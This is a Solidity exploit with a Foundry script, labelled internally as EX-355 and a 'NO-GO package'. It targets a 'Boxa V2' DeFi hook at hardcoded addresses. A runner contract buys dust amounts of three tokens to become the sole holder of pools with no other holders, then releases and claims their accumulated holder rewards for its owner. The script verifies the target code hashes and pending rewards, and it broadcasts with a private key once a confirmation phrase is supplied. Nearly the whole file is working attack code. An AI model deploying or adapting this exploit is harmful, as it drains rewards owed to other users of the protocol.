// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

interface Vm355 {
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20355 { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns(bool); }
interface IHook355 {
    function releaseHolderRewards(bytes32 poolId) external;
    function claimRewards(address token, address to) external;
}
interface IPM355 {
    struct SwapParams { bool zeroForOne; int256 amountSpecified; uint160 sqrtPriceLimitX96; }
    struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PoolKey memory key, SwapParams memory params, bytes calldata hookData) external returns (int256);
    function take(address currency, address to, uint256 amount) external;
    function settle() external payable returns (uint256);
    function sync(address currency) external;
}

/// @notice Two-step Boxa V2 zero-holder reward capture (EX-355, NO-GO package).
/// tx1 deploy (this contract), tx2 buyAll (dust native HYPE -> sole holder), tx3 claimAll (release+claim).
/// Single call-frame buy+claim reverts / returns status 2 (fork-proven); separate transactions are required.
contract BoxaV2Runner {
    IPM355 constant PM = IPM355(0xE2e105d3F7209A9DA11f83cCf3E7398a753823F1);
    address constant HOOK = 0x5125Be1752dE3c7dC16D68Fa10b2D6236697eAeC;
    address constant NATIVE = address(0);
    address public immutable owner;
    address public curToken;

    constructor() { owner = msg.sender; }
    receive() external payable {}
    modifier onlyOwner() { require(msg.sender == owner, "owner"); _; }

    function buyAll(address[] calldata tokens) external payable onlyOwner {
        require(tokens.length > 0 && msg.value > 0, "empty");
        uint256 share = msg.value / tokens.length;
        for (uint256 i = 0; i < tokens.length; i++) {
            curToken = tokens[i];
            PM.unlock(abi.encode(share));
        }
    }

    function claimAll(address[] calldata tokens, bytes32[] calldata pids) external onlyOwner {
        require(tokens.length == pids.length && tokens.length > 0, "len");
        for (uint256 i = 0; i < tokens.length; i++) {
            IHook355(HOOK).releaseHolderRewards(pids[i]);
            IHook355(HOOK).claimRewards(tokens[i], address(this));
        }
        uint256 bal = address(this).balance;
        if (bal > 0) payable(owner).transfer(bal);
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(PM), "pm");
        uint256 amountIn = abi.decode(data, (uint256));
        address token = curToken;
        IPM355.PoolKey memory key = IPM355.PoolKey({currency0: NATIVE, currency1: token, fee: 0, tickSpacing: 200, hooks: HOOK});
        int256 d = PM.swap(key, IPM355.SwapParams({zeroForOne: true, amountSpecified: -int256(amountIn), sqrtPriceLimitX96: 4295128740}), "");
        int128 d0 = int128(d >> 128); int128 d1 = int128(d);
        if (d0 < 0) PM.settle{value: uint256(uint128(-d0))}();
        if (d1 > 0) PM.take(token, address(this), uint256(uint128(d1)));
        return "";
    }

    function rescueToken(address token) external onlyOwner {
        uint256 b = IERC20355(token).balanceOf(address(this));
        if (b > 0) IERC20355(token).transfer(owner, b);
    }
}

/// @notice Guarded Foundry script: default dry-run preflight only; broadcast requires explicit env gate + key.
contract CaptureScript {
    Vm355 private constant vm = Vm355(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 private constant CHAINID = 99901;
    address private constant HOOK = 0x5125Be1752dE3c7dC16D68Fa10b2D6236697eAeC;
    address private constant LAUNCHER = 0x5999C897033A2425Aac81ab2A2dE85E5c6350194;
    address private constant PM = 0xE2e105d3F7209A9DA11f83cCf3E7398a753823F1;
    bytes32 private constant HOOK_HASH = 0x47aec2855e286fc715f90e7c1f0f86120abc82cedabc4bcd012a78e5d24fa1e2;
    bytes32 private constant LAUNCHER_HASH = 0x563b6d9e4802f7acdb0040f5239063cf6ed1595537bddbc703c97d8739650664;
    bytes32 private constant PM_HASH = 0xbb5fb2091cfd38e71f56d14a2b6b5e71a22ac2b8e5881faa422ccf92b40df7a1;

    address private constant TOK_CHUTORO = 0xfE00d1B15c57E5Fb79e2cdBFBb2d626D83694e69;
    bytes32 private constant PID_CHUTORO = 0xdfc6125c176907979989e97f72e01e75ef637d0fded696980f84c3c9a2fb0c6b;
    address private constant TOK_NONONO = 0x19240df9BC1772D11239397d4F59BD33AeA0ca39;
    bytes32 private constant PID_NONONO = 0x9f7a84d178ce2f4746a310e5fcd29de4e73cbad1befc3992f544cee18c254f82;
    address private constant TOK_AMU = 0x9a466bBCC0338B69C65Bde42CA7D4dc6F8585120;
    bytes32 private constant PID_AMU = 0x223562ae5a2d9e3f1818633f078cf55cdc37ad3d069208b70638fd604006fff5;
    uint256 private constant DUST_PER_POOL = 100000000000; // 1e11 wei HYPE
    bytes32 private constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX355_BROADCAST");

    event log_named_uint(string key, uint256 val);

    function _staticUint(address to, bytes memory data) internal view returns (uint256 v, bool ok) {
        bytes memory ret;
        (ok, ret) = to.staticcall(data);
        if (ok && ret.length >= 32) v = abi.decode(ret, (uint256));
    }

    function run() external {
        require(block.chainid == CHAINID, "ABORT: wrong chain id (want 99901)");
        require(HOOK.code.length == 17855 && HOOK.codehash == HOOK_HASH, "ABORT: Hook code changed");
        require(LAUNCHER.code.length == 17520 && LAUNCHER.codehash == LAUNCHER_HASH, "ABORT: Launcher code changed");
        require(PM.code.length == 24009 && PM.codehash == PM_HASH, "ABORT: PoolManager code changed");

        bytes32[3] memory pids = [PID_CHUTORO, PID_NONONO, PID_AMU];
        address[3] memory toks = [TOK_CHUTORO, TOK_NONONO, TOK_AMU];
        uint256 total;
        for (uint256 i = 0; i < 3; i++) {
            (uint256 p, bool okp) = _staticUint(HOOK, abi.encodeWithSelector(bytes4(0xa9f9795b), pids[i]));
            require(okp && p > 0, "ABORT: pending is zero/changed");
            (uint256 es, bool oke) = _staticUint(toks[i], abi.encodeWithSelector(bytes4(0xdc95029c)));
            require(oke && es == 0, "ABORT: pool no longer zero-holder");
            emit log_named_uint("pending_wei", p);
            emit log_named_uint("earning_supply", es);
            total += p;
        }
        emit log_named_uint("total_pending_wei", total);

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        if (!(keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0)) {
            emit log_named_uint("dry_run", 1);
            emit log_named_uint("net_before_gas_wei", 4610175449999997);
            emit log_named_uint("warning_profit_below_5usd_and_gateway_paused", 1);
            return;
        }
        address sender = vm.addr(pk);
        emit log_named_uint("broadcast_sender", uint160(sender));
        vm.startBroadcast(pk);
        BoxaV2Runner runner = new BoxaV2Runner();
        address[] memory tokenList = new address[](3);
        bytes32[] memory pidList = new bytes32[](3);
        for (uint256 i = 0; i < 3; i++) { tokenList[i] = toks[i]; pidList[i] = pids[i]; }
        runner.buyAll{value: 3 * DUST_PER_POOL}(tokenList);
        runner.claimAll(tokenList, pidList);
        vm.stopBroadcast();
        emit log_named_uint("runner", uint160(address(runner)));
    }
}
